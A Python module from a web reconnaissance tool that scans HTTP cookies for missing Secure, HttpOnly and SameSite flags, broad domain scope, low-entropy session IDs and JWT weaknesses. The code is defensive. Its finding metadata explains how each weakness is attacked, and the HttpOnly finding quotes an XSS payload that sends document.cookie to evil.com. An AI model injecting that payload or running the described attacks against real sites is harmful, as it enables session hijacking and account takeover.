"""
Cookie security scanner for WebRipper Recon.

Analyzes cookies from HTTP responses for security flags, scope,
entropy, JWT analysis, and sensitive data exposure.
"""

from __future__ import annotations

import base64
import json
import math
import re
import time
from typing import Dict, List, Optional
from urllib.parse import urlparse

from .base import BaseScanner
from ..models import Finding, ScanResult, Severity


def _entropy(data: str) -> float:
    """Calculate Shannon entropy of a string."""
    if not data:
        return 0.0
    freq: Dict[str, int] = {}
    for c in data:
        freq[c] = freq.get(c, 0) + 1
    length = len(data)
    return -sum((count / length) * math.log2(count / length) for count in freq.values())


def _decode_jwt_part(part: str) -> dict:
    """Decode a single JWT segment (header or payload)."""
    try:
        padded = part + "=" * ((4 - len(part) % 4) % 4)
        decoded = base64.urlsafe_b64decode(padded)
        parsed = json.loads(decoded)
        return parsed if isinstance(parsed, dict) else {}
    except Exception:
        return {}


# CSRF-token cookies that client-side JS must read by design: Django's
# csrftoken (CSRF_COOKIE_HTTPONLY=False default, the documented
# double-submit pattern), Angular/Laravel XSRF-TOKEN, and kin. Flagging
# their missing HttpOnly is a framework-ignorant false positive; Secure
# and SameSite observations for the same cookie still stand.
JS_READABLE_CSRF_COOKIES = frozenset({
    "csrftoken", "csrf_token", "csrf-token", "xsrf-token", "xsrf_token",
    "_csrf", "csrf", "x-csrf-token",
})


def is_js_readable_csrf_cookie(name: str) -> bool:
    return (name or "").strip().lower() in JS_READABLE_CSRF_COOKIES


class CookieScanner(BaseScanner):
    """Analyzes cookies for security flags, scope, JWT issues, and sensitive data."""

    @property
    def name(self) -> str:
        return "cookies"

    @property
    def description(self) -> str:
        return "Analyzes cookies for security flags, entropy, JWT issues, and sensitive data"

    def scan(self) -> ScanResult:
        start = time.time()
        cookies = self._collect_cookies()
        self._log(f"Analyzing {len(cookies)} cookies...")
        seen_titles: set = set()

        for cookie_str, source_url in cookies:
            self._analyze_cookie(cookie_str, source_url, seen_titles=seen_titles)

        self._log(f"Cookie scan complete: {len(self._findings)} findings")
        return self._build_result(start, cookies_analyzed=len(cookies))

    def _emit_unique(self, finding: Finding, seen_titles: Optional[set]) -> None:
        if seen_titles is not None:
            if finding.title in seen_titles:
                return
            seen_titles.add(finding.title)
        self._add_finding(finding)

    def _collect_cookies(self) -> List[tuple]:
        """Collect Set-Cookie headers from downloaded responses and captured requests."""
        cookies: List[tuple] = []
        if not self._report:
            return cookies

        def _extract_from_headers(hdrs: object, src_url: str) -> None:
            if not hdrs or not isinstance(hdrs, dict):
                return
            for key, value in hdrs.items():
                if str(key).lower() == "set-cookie" and value:
                    if isinstance(value, list):
                        for v in value:
                            if isinstance(v, str) and v.strip():
                                cookies.append((v.strip(), src_url))
                    elif isinstance(value, str):
                        for v in value.split("\n"):
                            if v.strip():
                                cookies.append((v.strip(), src_url))

        files = getattr(self._report, "files", None) or getattr(self._report, "downloaded_files", None) or []
        for f in files:
            _extract_from_headers(getattr(f, "response_headers", None), getattr(f, "url", "") or "")

        captured = getattr(self._report, "captured_requests", None) or []
        for req in captured:
            if not isinstance(req, dict):
                continue
            req_url = req.get("url", "") if isinstance(req.get("url"), str) else ""
            _extract_from_headers(req.get("response_headers") or req.get("headers"), req_url)

        return cookies

    def _analyze_cookie(
        self, cookie_str: str, url: str, seen_titles: Optional[set] = None,
    ) -> None:
        parts = cookie_str.split(";")
        name_value = parts[0].strip()
        eq_idx = name_value.find("=")
        if eq_idx < 0:
            return
        name = name_value[:eq_idx].strip()
        value = name_value[eq_idx + 1:].strip()

        target_host = (urlparse(self._settings.url).hostname or "").lower()
        attributes = [p.strip().lower() for p in parts[1:]]
        has_secure = any(a == "secure" for a in attributes)
        has_httponly = any(a == "httponly" for a in attributes)

        samesite_val: object = None
        for a in attributes:
            if a == "samesite" or a.startswith("samesite="):
                samesite_val = a.split("=", 1)[1].strip() if "=" in a else ""
                break

        # Security flags
        if not has_secure:
            self._emit_unique(Finding(
                severity=Severity.HIGH, category="cookies",
                title=f"Cookie '{name}' missing Secure flag",
                description="Cookie can be sent over unencrypted HTTP connections.",
                evidence=cookie_str[:200],
                url=url,
                remediation="Add the Secure flag: Set-Cookie: name=value; Secure",
                metadata={
                    "exploit": "On a network with HTTP available, attacker forces a request to http://target.com (via image tag, redirect, or WiFi captive portal). The cookie is sent in plaintext and captured with Wireshark.",
                    "impact": "Session hijacking via network sniffing",
                    "cwe": "CWE-614", "owasp": "A02:2021 Cryptographic Failures",
                    "time_to_exploit": "~3 minutes on shared network",
                },
            ), seen_titles)

        if not has_httponly and not is_js_readable_csrf_cookie(name):
            self._emit_unique(Finding(
                severity=Severity.HIGH, category="cookies",
                title=f"Cookie '{name}' missing HttpOnly flag",
                description="Cookie accessible to JavaScript via document.cookie.",
                evidence=cookie_str[:200],
                url=url,
                remediation="Add HttpOnly flag: Set-Cookie: name=value; HttpOnly",
                metadata={
                    "exploit": "Any XSS vulnerability on the site can steal this cookie: <script>fetch('https://evil.com/steal?c='+document.cookie)</script>. Attacker gets the session cookie and logs in as the victim.",
                    "impact": "Session hijacking via XSS — one XSS = account takeover",
                    "cwe": "CWE-1004", "owasp": "A05:2021 Security Misconfiguration",
                    "time_to_exploit": "~1 minute if XSS exists",
                },
            ), seen_titles)

        if samesite_val is None or samesite_val not in ("lax", "strict", "none"):
            self._emit_unique(Finding(
                severity=Severity.MEDIUM, category="cookies",
                title=f"Cookie '{name}' missing SameSite flag",
                description="Cookie may be sent with cross-site requests (CSRF risk).",
                evidence=cookie_str[:200],
                url=url,
                remediation="Add SameSite=Lax or SameSite=Strict: Set-Cookie: name=value; SameSite=Lax",
                metadata={
                    "exploit": "Without SameSite, the cookie is sent with cross-origin form submissions. Attacker on evil.com creates a form that submits to target.com/api/transfer?amount=10000&to=attacker. The victim's cookie authenticates the request.",
                    "impact": "CSRF attacks — attacker performs actions as the victim",
                    "cwe": "CWE-1275", "owasp": "A01:2021 Broken Access Control",
                    "time_to_exploit": "~5 minutes",
                },
            ), seen_titles)
        elif samesite_val == "none":
            if not has_secure:
                self._emit_unique(Finding(
                    severity=Severity.HIGH, category="cookies",
                    title=f"Cookie '{name}' uses SameSite=None without Secure flag",
                    description="Cookie sets SameSite=None without Secure, which modern browsers reject and older clients send over plaintext cross-site HTTP requests.",
                    evidence=cookie_str[:200],
                    url=url,
                    remediation="Add the Secure flag or change to SameSite=Lax/Strict if cross-site transmission is not required.",
                    metadata={
                        "exploit": "Cookie allows cross-site requests without transport encryption protection.",
                        "impact": "Cross-site request forgery and plaintext cookie exposure",
                        "cwe": "CWE-1275", "owasp": "A01:2021 Broken Access Control",
                        "time_to_exploit": "~5 minutes",
                    },
                ), seen_titles)
            else:
                self._emit_unique(Finding(
                    severity=Severity.LOW, category="cookies",
                    title=f"Cookie '{name}' uses SameSite=None (cross-site enabled)",
                    description="Cookie explicitly sets SameSite=None, allowing cross-site transmission (CSRF risk if used for authentication).",
                    evidence=cookie_str[:200],
                    url=url,
                    remediation="Use SameSite=Lax or SameSite=Strict unless third-party cross-site embedding is explicitly required.",
                    metadata={
                        "exploit": "With SameSite=None, the browser attaches this cookie to cross-origin requests from third-party sites (CSRF).",
                        "impact": "Cross-site request forgery exposure if not mitigated by CSRF tokens",
                        "cwe": "CWE-1275", "owasp": "A01:2021 Broken Access Control",
                        "time_to_exploit": "~5 minutes",
                    },
                ), seen_titles)

        # Cookie scope (parse Domain ONLY from cookie attributes, never from cookie name/value)
        domain = ""
        for a in attributes:
            if a.startswith("domain="):
                domain = a.split("=", 1)[1].strip()
                break
        if domain:
            clean_dom = domain.lstrip(".").rstrip(".")
            if clean_dom.count(".") >= 1 and target_host:
                host_matches = (target_host == clean_dom) or target_host.endswith("." + clean_dom)
                if host_matches:
                    self._emit_unique(Finding(
                        severity=Severity.MEDIUM, category="cookies",
                        title=f"Cookie '{name}' has broad domain scope: {domain}",
                        description="Cookie specifies a Domain attribute, scoping it across subdomains and increasing attack surface.",
                        evidence=f"domain={domain}",
                        url=url,
                        remediation="Omit the Domain attribute so the cookie is host-only (scoped strictly to the origin host per RFC 6265).",
                        metadata={
                            "exploit": f"Cookie is shared across ALL {clean_dom} subdomains. If ANY subdomain is compromised (e.g., legacy or dev subdomain), the attacker reads this cookie. Every subdomain becomes an entry point.",
                            "impact": "Session hijacking via subdomain compromise",
                            "cwe": "CWE-1004", "owasp": "A05:2021 Security Misconfiguration",
                            "time_to_exploit": "~15 minutes (requires subdomain compromise)",
                        },
                    ), seen_titles)

        # Session entropy (match session tokens on identifier boundaries, not substrings like "sidebar")
        name_lower = name.lower()
        is_session_cookie = bool(
            re.search(
                r"(?:^|[._\-])(?:session(?:id)?|sess(?:id)?|sid|phpsessid|jsessionid|aspsessionid\w*|asp\.net_sessionid)(?:$|[._\-])"
                r"|(?:phpsessid|jsessionid|asp\.net_sessionid)",
                name_lower,
            )
        )
        if len(value) >= 8 and is_session_cookie:
            ent = _entropy(value)
            if ent < 3.0:
                self._emit_unique(Finding(
                    severity=Severity.HIGH, category="cookies",
                    title=f"Low-entropy session cookie: {name}",
                    description=f"Session ID has low entropy ({ent:.1f} bits/char) — may be predictable.",
                    evidence=f"{name}={value[:50]} (entropy: {ent:.2f})",
                    url=url,
                    remediation="Use cryptographically secure random session IDs (at least 128 bits of entropy). Use your framework's built-in session management.",
                    metadata={
                        "exploit": f"Low entropy ({ent:.1f}) means the session ID follows a pattern. Attacker writes a script to brute-force or predict valid session IDs, trying sequential/incremented values until one works.",
                        "impact": "Session hijacking via prediction — attacker logs in as any user",
                        "cwe": "CWE-330", "owasp": "A02:2021 Cryptographic Failures",
                        "time_to_exploit": "~30 minutes to script brute-forcer",
                    },
                ), seen_titles)

        # JWT detection
        if value.count(".") == 2 and value.startswith("eyJ"):
            parts_jwt = value.split(".")
            header = _decode_jwt_part(parts_jwt[0])
            payload = _decode_jwt_part(parts_jwt[1])

            if header or payload:
                raw_alg = header.get("alg")
                alg = str(raw_alg) if raw_alg is not None else "unknown"
                claims_str = json.dumps(payload, indent=2)[:500]

                sev = Severity.INFO
                exploit = "JWT in cookie exposes token claims to client-side inspection."

                if alg.lower() == "none":
                    sev = Severity.CRITICAL
                    exploit = "JWT uses 'alg: none' — attacker modifies the payload (e.g., changes user_id or role), removes the signature, and the server accepts it as valid. Full authentication bypass."
                elif alg.upper().startswith("HS") and payload.get("role") in ("admin", "superadmin", "root"):
                    sev = Severity.HIGH
                    exploit = f"JWT contains role='{payload.get('role')}' with HMAC signing. If the secret is weak, attacker brute-forces it with jwt-cracker, then forges tokens with any role."

                self._emit_unique(Finding(
                    severity=sev, category="cookies",
                    title=f"JWT cookie: {name} (alg: {alg})",
                    description=f"JWT token found in cookie with algorithm '{alg}'.",
                    evidence=f"Header: {json.dumps(header)}\nPayload: {claims_str}",
                    url=url,
                    remediation="Use RS256 or ES256 instead of HS256. Never use 'alg: none'. Keep signing keys secret and rotate regularly.",
                    metadata={
                        "exploit": exploit,
                        "impact": "Token forgery, privilege escalation, authentication bypass" if sev != Severity.INFO else "Information disclosure",
                        "cwe": "CWE-347" if sev != Severity.INFO else "",
                        "owasp": "A02:2021 Cryptographic Failures",
                        "time_to_exploit": "~5 minutes for alg:none, ~1 hour for weak HMAC secret",
                    },
                ), seen_titles)
